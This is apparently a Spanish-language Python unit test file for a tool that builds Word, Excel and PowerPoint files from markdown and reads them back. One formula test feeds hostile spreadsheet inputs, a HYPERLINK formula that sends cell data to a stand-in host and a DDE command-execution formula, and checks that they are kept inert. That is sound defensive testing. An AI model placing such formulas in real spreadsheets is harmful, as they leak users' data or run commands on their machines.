import unittest
import zipfile
from xml.etree import ElementTree

from apoyo import ConCarpeta
from vision import diapositivas, excel, lector, oficina, word

INFORME = """# Redes

Los **paquetes** llegan *por partes* y `TCP` los ordena & confirma: 2 * 3 * 4.

- uno
  - dentro
1. primero

| Protocolo | Confirma |
|---|---|
| TCP | sí |
| UDP |

> Una cita

---

```python
if a < b:
    print("**esto no es negrita**")
```
"""
ESPERADO = """Redes
Los paquetes llegan por partes y TCP los ordena & confirma: 2 * 3 * 4.
•\tuno
•\tdentro
1.\tprimero
Protocolo | Confirma
TCP | sí
UDP |

Una cita
if a < b:
    print("**esto no es negrita**")"""
GASTOS = """# Gastos de diciembre

| Gasto | Monto |
|---|---|
| Luz | $20 |
| Agua | $10.50 |
| **Total** | $99 |
"""
AGUA = """# El agua
Ciencias Naturales

## Por qué importa
- Es **esencial** & <única>
  - Solo el 2.5 % es dulce
1. Primero

### Un ejemplo
| **Uso** | Litros |
|---|---|
| Ducha | 80 |

---
Sin título, pero aparte

**Diapositiva 4: El ciclo**
```python
# esto no es un título
```
"""


class Office(ConCarpeta):
    def guardar(self, formato, crear, texto, con_original=True):
        ruta = self.carpeta / f"a{formato}"
        ruta.write_bytes(crear(texto))
        with zipfile.ZipFile(ruta) as archivo:
            partes = {n: archivo.read(n) for n in archivo.namelist()}
        for nombre, parte in partes.items():
            if nombre != oficina.ORIGINAL:
                ElementTree.fromstring(parte)  # bien formado: si no, Office dice que está dañado
                tipo = nombre.endswith(".rels") or nombre == "[Content_Types].xml"
                self.assertTrue(tipo or f'PartName="/{nombre}"'.encode() in partes["[Content_Types].xml"], nombre)
        if not con_original:
            with zipfile.ZipFile(ruta, "w") as archivo:
                for nombre, parte in partes.items():
                    if nombre != oficina.ORIGINAL:
                        archivo.writestr(nombre, parte)
        return ruta

    # Word

    def test_lo_que_se_ve_en_word(self):
        texto = lector.leer(self.guardar(".docx", word.crear, INFORME, con_original=False))
        self.assertEqual([linea.rstrip() for linea in texto.split("\n")], ESPERADO.split("\n"))

    def test_las_partes_estan_bien_formadas(self):
        ruta = self.guardar(".docx", word.crear, INFORME + "\x00\x0b\ud83d raro <&> \"")
        with zipfile.ZipFile(ruta) as documento:
            cuerpo = documento.read("word/document.xml").decode()
        self.assertIn('w:val="Heading1"', cuerpo)
        self.assertEqual((cuerpo.count("<w:tbl>"), cuerpo.count("<w:tr>"), cuerpo.count("<w:tc>")), (1, 3, 6))

    def test_guarda_el_original_mientras_nadie_lo_cambie(self):
        self.assertEqual(oficina.original(self.guardar(".docx", word.crear, INFORME)), INFORME)
        self.assertIsNone(oficina.original(self.guardar(".docx", word.crear, INFORME, con_original=False)))
        danado = self.carpeta / "b.docx"
        danado.write_bytes(b"no es un zip")
        self.assertIsNone(oficina.original(danado))

    # Excel

    def test_el_total_lo_suma_el_programa(self):
        ruta = self.guardar(".xlsx", excel.crear, GASTOS)
        self.assertIn("| Total | =SUM(B2:B3) → 30.5 |", lector.leer(ruta))
        otra = excel.crear(lector.leer(ruta).replace("$20", "$25"))  # y se actualiza al corregirlo
        ruta.write_bytes(otra)
        self.assertIn("→ 35.5 |", lector.leer(ruta))
        ruta = self.guardar(".xlsx", excel.crear, GASTOS, con_original=False)
        self.assertEqual(lector.leer(ruta), "[hoja Gastos de diciembre]\nGasto | Monto\nLuz | 20\nAgua | 10.5\nTotal | 30.5")

    def test_los_titulos_no_son_datos(self):
        """«Ana | 9» quedaba en azul y centrado, como si fuera el nombre de las columnas."""
        for texto, faltan, suma in (
            ("Gasto,Monto\nLuz,20\nTotal,", "", "B2:B2"), ("Luz,20\nAgua,10\nTotal,", "los títulos", "B1:B2"),
            ("Gasto,2025,2026\nLuz,20,30\nTotal,,", "", None), ("Mis gastos", "los datos", None),
        ):
            with self.subTest(texto):
                self.assertEqual(" ".join(excel.le_falta(texto).split(" ")[:2]).strip(","), faltan)
                ruta = self.guardar(".xlsx", excel.crear, texto)
                with zipfile.ZipFile(ruta) as archivo:
                    primera = archivo.read("xl/worksheets/sheet1.xml").decode().split("</row>")[0]
                self.assertEqual(f's="{1 + excel.TITULO * len(excel.FORMAS)}"' in primera, "Gasto" in texto)
                if suma:
                    self.assertIn(f"=SUM({suma})", lector.leer(ruta))

    def test_cada_celda_es_lo_que_parece(self):
        for texto, valor in (
            ("20", 20), ("-3.5", -3.5), ("$1,234.50", 1234.5), ("1.234,56 €", 1234.56), ("12,345", 12345), ("1,5", 1.5),
            ("3.142", 3.142), ("$1.500", 1500), ("15%", 0.15), ("2026-12-25", 46381), ("25/12/2026", 46381), ("0.125", 0.125),
            ("0991234567", "0991234567"), ("31/02/2027", "31/02/2027"), ("4539 1488 0343 6467", "4539 1488 0343 6467"),
            ("123456789012", "123456789012"), ("08:00 - 10:00", "08:00 - 10:00"), ("", ""), ("a-1", "a-1"),
        ):
            with self.subTest(texto):
                self.assertEqual(excel._valor(texto)[0], valor)

    def test_las_formulas_solo_hacen_cuentas(self):
        tabla = "| Cosa | Cuántas | Precio | Subtotal |\n|---|---|---|---|\n| Pan | 3 | $0.25 | {} |\n| Total | | | |"
        for formula, queda in (
            ("=B2*C2", "=B2*C2 → 0.75"), ("=suma(B2:C2)*2", "=SUM(B2:C2)*2 → 6.5"), ("=$B$2+1", "=B2+1 → 4"),
            ('=HYPERLINK("http://malo.com?x="&A1)', None), ("=cmd|'/c calc'!A1", None), ("=D2+1", None), ("=A2+1", None),
        ):
            with self.subTest(formula):
                ruta = self.guardar(".xlsx", excel.crear, tabla.format(formula))
                with zipfile.ZipFile(ruta) as archivo:
                    hoja = archivo.read("xl/worksheets/sheet1.xml").decode()
                self.assertEqual("<f>" in hoja.split('r="3"')[0], bool(queda))
                self.assertIn(queda or formula.split("|")[0], lector.leer(ruta))

    def test_csv_y_varias_hojas(self):
        ruta = self.guardar(".xlsx", excel.crear, 'Nombre;Nota\n"Ana; María";9,5\nPromedio;8', con_original=False)
        self.assertEqual(lector.leer(ruta), "[hoja Hoja1]\nNombre | Nota\nAna; María | 9.5\nPromedio | 9.5")
        hojas = "## Uno/dos\n| a | b |\n| 1 | 2 |\n\n## Uno/dos\nsuelto\n| a | b |\n| 3 | 4 |"
        ruta = self.guardar(".xlsx", excel.crear, hojas, con_original=False)
        self.assertEqual([lugar for lugar, _ in lector.paginas(ruta)], ["hoja Uno dos", "hoja Uno dos 2"])
        self.guardar(".xlsx", excel.crear, "")

    # PowerPoint

    def test_cada_titulo_es_una_diapositiva(self):
        ruta = self.guardar(".pptx", diapositivas.crear, AGUA, con_original=False)
        paginas = [texto.split("\n") for _, texto in lector.paginas(ruta)]
        self.assertEqual([p[0] for p in paginas], ["El agua", "Por qué importa", "Sin título, pero aparte", "El ciclo"])
        self.assertEqual(paginas[0][1:], ["Ciencias Naturales"])
        self.assertEqual(paginas[1][1:6], ["Es esencial & <única>", "Solo el 2.5 % es dulce", "Primero", "Un ejemplo", "Uso | Litros"])
        self.assertIn("# esto no es un título", paginas[3])
        self.assertEqual(lector.leer(self.guardar(".pptx", diapositivas.crear, AGUA)), AGUA)

    def test_el_titulo_puede_venir_sin_marcas(self):
        for comienzo, titulo in {
            "El agua": "El agua", "**Título:** El agua": "El agua", "**El agua**": "El agua", "# El agua": "El agua",
            "El agua es vida. Cuídala.": "", "- uno": "", "1. Uno": "", "| a | b |": "",
        }.items():
            with self.subTest(comienzo):
                self.assertEqual([t for t, _ in diapositivas._separar(f"{comienzo}\n\n##El Sol\n- a")], [titulo, "El Sol"])
        self.assertNotIn("#", lector.leer(self.guardar(".docx", word.crear, "##El Sol\nEs una estrella.", con_original=False)))

    def test_si_no_cabe_sigue_en_otra(self):
        largo = "# Portada\n\n# Mucho\n" + "\n".join(f"- {'palabra ' * 25}{i}" for i in range(20))
        ruta = self.guardar(".pptx", diapositivas.crear, largo, con_original=False)
        paginas = [texto for _, texto in lector.paginas(ruta)]
        self.assertGreater(len(paginas), 3)
        self.assertTrue(all(p.startswith("Mucho\n") for p in paginas[1:]))
        self.assertEqual(sum(p.count("palabra ") for p in paginas), 500)
        for raro in "", "sin título", "| solo | tabla |", "# " + "título larguísimo " * 20:
            self.guardar(".pptx", diapositivas.crear, raro)


if __name__ == "__main__":
    unittest.main()
